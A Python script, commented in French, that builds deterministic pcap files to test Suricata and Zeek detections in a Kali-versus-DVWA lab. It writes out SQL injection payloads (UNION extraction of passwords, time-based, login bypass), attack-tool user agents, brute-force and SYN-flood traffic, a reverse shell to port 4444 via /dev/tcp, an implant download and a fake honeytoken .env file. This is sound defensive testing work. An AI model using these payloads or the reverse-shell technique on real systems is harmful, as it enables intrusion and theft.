#!/usr/bin/env python3
"""Génère les pcaps de test des détections réseau (Suricata et Zeek).

Chaque pcap rejoue UN comportement du laboratoire entre Kali (192.168.10.10)
et la cible (192.168.10.20) : scan SYN, injection SQL, outils d'attaque,
brute force SSH, inondation SYN, jeton piège, navigation normale…
Les sessions TCP sont complètes (poignée de main, numéros de séquence et
accusés de réception cohérents, fermeture) : Suricata et Zeek les analysent
comme du vrai trafic, couche application comprise.

Génération DÉTERMINISTE : horodatages fixes, numéros de séquence tirés d'un
générateur aléatoire à graine fixe. Relancer le script produit exactement
les mêmes octets ; « --check » le vérifie (utile en CI).

Usage :
    python detections/tests/pcaps/generate.py           # réécrit les pcaps
    python detections/tests/pcaps/generate.py --check   # code 1 si un pcap diffère

Dépendance : scapy==2.8.0 (pip install scapy==2.8.0).
Résultats attendus : detections/tests/suricata/expected.yml et
detections/tests/zeek/expected.yml.
"""

from __future__ import annotations

import argparse
import random
import sys
import tempfile
from collections.abc import Callable
from pathlib import Path

from scapy.layers.inet import IP, TCP
from scapy.layers.l2 import Ether
from scapy.packet import Packet, Raw
from scapy.utils import wrpcap

HERE = Path(__file__).resolve().parent

# Plan d'adressage du réseau surveillé (config/lab.yml).
KALI = "192.168.10.10"
TARGET = "192.168.10.20"
MACS = {KALI: "00:50:56:3a:10:0a", TARGET: "00:50:56:3a:10:14"}

# 2026-11-28T10:00:00Z : horodatage de départ de chaque capture.
BASE_TIME = 1795860000.0

# Options TCP d'un vrai système (MSS, SACK, échelle de fenêtre). Seul hping3
# (pcap syn_flood) envoie des SYN sans option : c'est ce qui le distingue
# (règle Suricata 1000008).
CLIENT_SYN_OPTIONS = [("MSS", 1460), ("SAckOK", b""), ("NOP", None), ("WScale", 7)]
SERVER_SYN_OPTIONS = [
    ("MSS", 1460),
    ("NOP", None),
    ("NOP", None),
    ("SAckOK", b""),
    ("NOP", None),
    ("WScale", 7),
]
# nmap -sS : un SYN avec la seule option MSS et une fenêtre de 1024.
NMAP_SYN_OPTIONS = [("MSS", 1460)]

FIREFOX_UA = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
# User-Agent par défaut de Nikto 2.5.0 (nikto.conf.default).
NIKTO_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/74.0.3729.169 Safari/537.36"
)
SQLMAP_UA = "sqlmap/1.9.11#stable (https://sqlmap.org)"
HYDRA_UA = "Mozilla/5.0 (Hydra)"
NMAP_NSE_UA = "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)"
HTTP_DATE = "Sat, 28 Nov 2026 10:00:00 GMT"
SSH_SERVER_BANNER = b"SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5\r\n"
MSS = 1400


class Capture:
    """Liste de paquets horodatés, écrite en pcap à la fin."""

    def __init__(self, seed: int) -> None:
        self.packets: list[Packet] = []
        self.time = BASE_TIME
        self.rng = random.Random(seed)
        self.ip_id = 1

    def add(self, src: str, dst: str, tcp: TCP, payload: bytes = b"", gap: float = 0.0005) -> None:
        self.time += gap
        frame = (
            Ether(src=MACS[src], dst=MACS[dst])
            / IP(src=src, dst=dst, id=self.ip_id, ttl=64, flags="DF")
            / tcp
        )
        if payload:
            frame = frame / Raw(load=payload)
        frame.time = round(self.time, 6)
        self.ip_id = (self.ip_id + 1) % 65536
        self.packets.append(frame)

    def wait(self, seconds: float) -> None:
        self.time += seconds


class Session:
    """Session TCP complète entre un client et un serveur."""

    def __init__(self, cap: Capture, client: str, cport: int, server: str, sport: int) -> None:
        self.cap, self.client, self.server = cap, client, server
        self.cport, self.sport = cport, sport
        self.cseq = cap.rng.randrange(2**32)
        self.sseq = cap.rng.randrange(2**32)

    def _seg(self, from_client: bool, flags: str, payload: bytes = b"", **extra) -> None:
        if from_client:
            src, dst, sport, dport = self.client, self.server, self.cport, self.sport
            seq, ack = self.cseq, self.sseq
        else:
            src, dst, sport, dport = self.server, self.client, self.sport, self.cport
            seq, ack = self.sseq, self.cseq
        tcp = TCP(
            sport=sport,
            dport=dport,
            seq=seq,
            ack=ack if "A" in flags else 0,
            flags=flags,
            window=extra.pop("window", 502),
            options=extra.pop("options", []),
        )
        self.cap.add(src, dst, tcp, payload, **extra)
        advance = len(payload) + (1 if ("S" in flags or "F" in flags) else 0)
        if from_client:
            self.cseq = (self.cseq + advance) % 2**32
        else:
            self.sseq = (self.sseq + advance) % 2**32

    def open(self) -> Session:
        self._seg(True, "S", window=64240, options=CLIENT_SYN_OPTIONS)
        self._seg(False, "SA", window=65160, options=SERVER_SYN_OPTIONS)
        self._seg(True, "A")
        return self

    def send(self, from_client: bool, data: bytes) -> None:
        """Envoie des données (découpées en segments) puis l'accusé de l'autre côté."""
        for start in range(0, len(data), MSS):
            self._seg(from_client, "PA", data[start : start + MSS])
        self._seg(not from_client, "A")

    def close(self) -> None:
        self._seg(True, "FA")
        self._seg(False, "FA")
        self._seg(True, "A")


def http_request(
    method: str, uri: str, ua: str, host: str = TARGET, body: bytes = b"", extra: str = ""
) -> bytes:
    lines = [
        f"{method} {uri} HTTP/1.1",
        f"Host: {host}",
        f"User-Agent: {ua}",
        "Accept: */*",
        "Connection: close",
    ]
    if extra:
        lines.append(extra)
    if body:
        lines += ["Content-Type: application/x-www-form-urlencoded", f"Content-Length: {len(body)}"]
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body


def http_response(
    status: str,
    body: bytes,
    ctype: str = "text/html; charset=UTF-8",
    server: str = "Apache/2.4.58 (Ubuntu)",
) -> bytes:
    head = [
        f"HTTP/1.1 {status}",
        f"Date: {HTTP_DATE}",
        f"Server: {server}",
        f"Content-Length: {len(body)}",
        f"Content-Type: {ctype}",
        "Connection: close",
    ]
    return ("\r\n".join(head) + "\r\n\r\n").encode() + body


def http_exchange(
    cap: Capture,
    request: bytes,
    response: bytes,
    client: str = KALI,
    server: str = TARGET,
    sport: int = 80,
    cport: int | None = None,
) -> None:
    """Une requête HTTP dans sa propre connexion TCP (Connection: close)."""
    port = cport if cport is not None else cap.rng.randrange(40000, 60000)
    session = Session(cap, client, port, server, sport).open()
    session.send(True, request)
    session.send(False, response)
    session.close()


PAGE = b"<html><head><title>DVWA</title></head><body>Damn Vulnerable Web App</body></html>\n"
NOT_FOUND = b"<html><body><h1>Not Found</h1></body></html>\n"


# --- Scénarios ---------------------------------------------------------------


def port_scan(cap: Capture) -> None:
    """S1 : nmap -sS, ports 1 à 150 (22 et 80 ouverts, les autres fermés)."""
    sport = 45222
    for port in range(1, 151):
        seq = cap.rng.randrange(2**32)
        cap.add(
            KALI,
            TARGET,
            TCP(sport=sport, dport=port, seq=seq, flags="S", window=1024, options=NMAP_SYN_OPTIONS),
            gap=0.002,
        )
        if port in (22, 80):
            sseq = cap.rng.randrange(2**32)
            cap.add(
                TARGET,
                KALI,
                TCP(
                    sport=port,
                    dport=sport,
                    seq=sseq,
                    ack=(seq + 1) % 2**32,
                    flags="SA",
                    window=64240,
                    options=SERVER_SYN_OPTIONS,
                ),
            )
            cap.add(
                KALI,
                TARGET,
                TCP(sport=sport, dport=port, seq=(seq + 1) % 2**32, flags="R", window=0),
            )
        else:
            cap.add(
                TARGET,
                KALI,
                TCP(sport=port, dport=sport, seq=0, ack=(seq + 1) % 2**32, flags="RA", window=0),
            )


def sqli_uri(cap: Capture) -> None:
    """S3 : injections SQL dans l'URI (UNION, booléenne, temporelle) contre DVWA."""
    for query in (
        "id=1%27%20UNION%20SELECT%20user%2C%20password%20FROM%20users--%20-&Submit=Submit",
        "id=1%20AND%205913%3D5913&Submit=Submit",
        "id=1%27%20AND%20SLEEP%285%29%20AND%20%27aBcD%27%3D%27aBcD&Submit=Submit",
    ):
        request = http_request(
            "GET",
            f"/dvwa/vulnerabilities/sqli/?{query}",
            FIREFOX_UA,
            extra="Cookie: security=low; PHPSESSID=labtest0001",
        )
        http_exchange(cap, request, http_response("200 OK", PAGE))
        cap.wait(1.0)


def sqli_post(cap: Capture) -> None:
    """Injection SQL dans le corps d'un formulaire (POST encodé)."""
    body = b"username=admin%27+OR+%271%27%3D%271&password=x&Login=Login"
    request = http_request("POST", "/dvwa/login.php", FIREFOX_UA, body=body)
    http_exchange(cap, request, http_response("302 Found", b""))


def ua_sqlmap(cap: Capture) -> None:
    """Première requête de sqlmap (sans charge) : seul le User-Agent le trahit."""
    request = http_request("GET", "/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit", SQLMAP_UA)
    http_exchange(cap, request, http_response("200 OK", PAGE))


def nikto_scan(cap: Capture) -> None:
    """S3 : Nikto 2.5 (User-Agent Chrome 74), 40 chemins inexistants en 4 s."""
    paths = [
        f"/{name}{ext}"
        for name in (
            "admin",
            "backup",
            "config",
            "db",
            "old",
            "test",
            "phpinfo",
            "server-status",
            "cgi-bin/test",
            "logs",
        )
        for ext in ("", ".php", ".bak", ".zip")
    ]
    for path in paths:
        http_exchange(
            cap, http_request("GET", path, NIKTO_UA), http_response("404 Not Found", NOT_FOUND)
        )
        cap.wait(0.1)


def ua_hydra_http(cap: Capture) -> None:
    """Hydra http-post-form contre la page de connexion de DVWA."""
    body = b"username=admin&password=123456&Login=Login"
    request = http_request("POST", "/dvwa/login.php", HYDRA_UA, body=body)
    http_exchange(cap, request, http_response("302 Found", b""))


def ua_nmap_nse(cap: Capture) -> None:
    """Script NSE de nmap (nmap -sC) : User-Agent « Nmap Scripting Engine »."""
    http_exchange(cap, http_request("GET", "/", NMAP_NSE_UA), http_response("200 OK", PAGE))


def ssh_session(cap: Capture, client_banner: bytes) -> None:
    session = Session(cap, KALI, cap.rng.randrange(40000, 60000), TARGET, 22).open()
    session.send(False, SSH_SERVER_BANNER)
    session.send(True, client_banner)
    # Paquets binaires (échange de clés, puis authentification chiffrée).
    session.send(True, bytes(cap.rng.randrange(256) for _ in range(256)))
    session.send(False, bytes(cap.rng.randrange(256) for _ in range(512)))
    session.close()


def ssh_bruteforce(cap: Capture) -> None:
    """S2 : Hydra contre OpenSSH, 12 sessions en 24 secondes."""
    for _ in range(12):
        ssh_session(cap, b"SSH-2.0-libssh_0.10.6\r\n")
        cap.wait(2.0)


def syn_flood(cap: Capture) -> None:
    """S5 : hping3 -S -p 80 -i u10000 : 200 SYN sans option, 100 paquets/s."""
    for index in range(200):
        sport = 1500 + index
        seq = cap.rng.randrange(2**32)
        cap.add(KALI, TARGET, TCP(sport=sport, dport=80, seq=seq, flags="S", window=64), gap=0.01)
        sseq = cap.rng.randrange(2**32)
        cap.add(
            TARGET,
            KALI,
            TCP(
                sport=80,
                dport=sport,
                seq=sseq,
                ack=(seq + 1) % 2**32,
                flags="SA",
                window=64240,
                options=SERVER_SYN_OPTIONS,
            ),
        )
        cap.add(
            KALI, TARGET, TCP(sport=sport, dport=80, seq=(seq + 1) % 2**32, flags="R", window=0)
        )


def honeytoken_http(cap: Capture) -> None:
    """Lecture du fichier piège /backup/.env en HTTP (après S3, lot 9)."""
    body = (
        b"DB_HOST=backup01\nDB_USER=backup\nDB_PASSWORD=Backup2026!\n"
        b"AWS_ACCESS_KEY_ID=AKIALABHONEYTKN00001\n"
        b"AWS_SECRET_ACCESS_KEY=lab/HoneyToken+NotARealSecret/0000000000001\n"
    )
    request = http_request("GET", "/backup/.env", "curl/8.5.0")
    http_exchange(cap, request, http_response("200 OK", body, ctype="text/plain"))


def benign_browsing(cap: Capture) -> None:
    """Trafic normal : pages web, une erreur 404, une recherche, une session SSH."""
    for uri, status, body in (
        ("/", "200 OK", PAGE),
        ("/dvwa/login.php", "200 OK", PAGE),
        ("/favicon.ico", "404 Not Found", NOT_FOUND),
        ("/dvwa/instructions.php", "200 OK", PAGE),
        ("/search?q=rock+and+roll&lang=fr", "200 OK", PAGE),
    ):
        http_exchange(cap, http_request("GET", uri, FIREFOX_UA), http_response(status, body))
        cap.wait(2.0)
    ssh_session(cap, b"SSH-2.0-OpenSSH_9.9p1 Debian-1\r\n")


def reverse_shell(cap: Capture) -> None:
    """T1059.004 : la cible ouvre un shell vers Kali:4444 (bash -i >& /dev/tcp/…)."""
    session = Session(cap, TARGET, 46210, KALI, 4444).open()
    session.send(
        True,
        b"bash: cannot set terminal process group (1187): Inappropriate ioctl "
        b"for device\nbash: no job control in this shell\n"
        b"www-data@target:/var/www/html$ ",
    )
    session.send(False, b"id\n")
    session.send(
        True,
        b"uid=33(www-data) gid=33(www-data) groups=33(www-data)\nwww-data@target:/var/www/html$ ",
    )
    session.close()


def ingress_tool(cap: Capture) -> None:
    """T1105 : la cible télécharge lab-implant.sh depuis Kali:8080 avec wget."""
    request = http_request("GET", "/lab-implant.sh", "Wget/1.21.4", host=f"{KALI}:8080")
    body = b"#!/bin/sh\necho 'lab-implant : script de demonstration inoffensif'\n"
    response = http_response(
        "200 OK", body, ctype="text/x-sh", server="SimpleHTTP/0.6 Python/3.13.9"
    )
    http_exchange(cap, request, response, client=TARGET, server=KALI, sport=8080)


SCENARIOS: dict[str, Callable[[Capture], None]] = {
    "port_scan": port_scan,
    "sqli_uri": sqli_uri,
    "sqli_post": sqli_post,
    "ua_sqlmap": ua_sqlmap,
    "nikto_scan": nikto_scan,
    "ua_hydra_http": ua_hydra_http,
    "ua_nmap_nse": ua_nmap_nse,
    "ssh_bruteforce": ssh_bruteforce,
    "syn_flood": syn_flood,
    "honeytoken_http": honeytoken_http,
    "benign_browsing": benign_browsing,
    "reverse_shell": reverse_shell,
    "ingress_tool": ingress_tool,
}


def write_all(directory: Path) -> list[Path]:
    paths = []
    for seed, (name, scenario) in enumerate(SCENARIOS.items(), start=1):
        cap = Capture(seed)
        scenario(cap)
        path = directory / f"{name}.pcap"
        wrpcap(str(path), cap.packets)
        paths.append(path)
    return paths


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument(
        "--check",
        action="store_true",
        help="vérifie que les pcaps versionnés sont à jour (aucune écriture)",
    )
    args = parser.parse_args()
    if not args.check:
        for path in write_all(HERE):
            print(f"écrit : {path.name}")
        return 0
    with tempfile.TemporaryDirectory() as tmp:
        stale = [
            path.name
            for path in write_all(Path(tmp))
            if not (HERE / path.name).exists()
            or (HERE / path.name).read_bytes() != path.read_bytes()
        ]
    if stale:
        print("pcaps à régénérer : " + ", ".join(stale), file=sys.stderr)
        return 1
    print("pcaps à jour.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
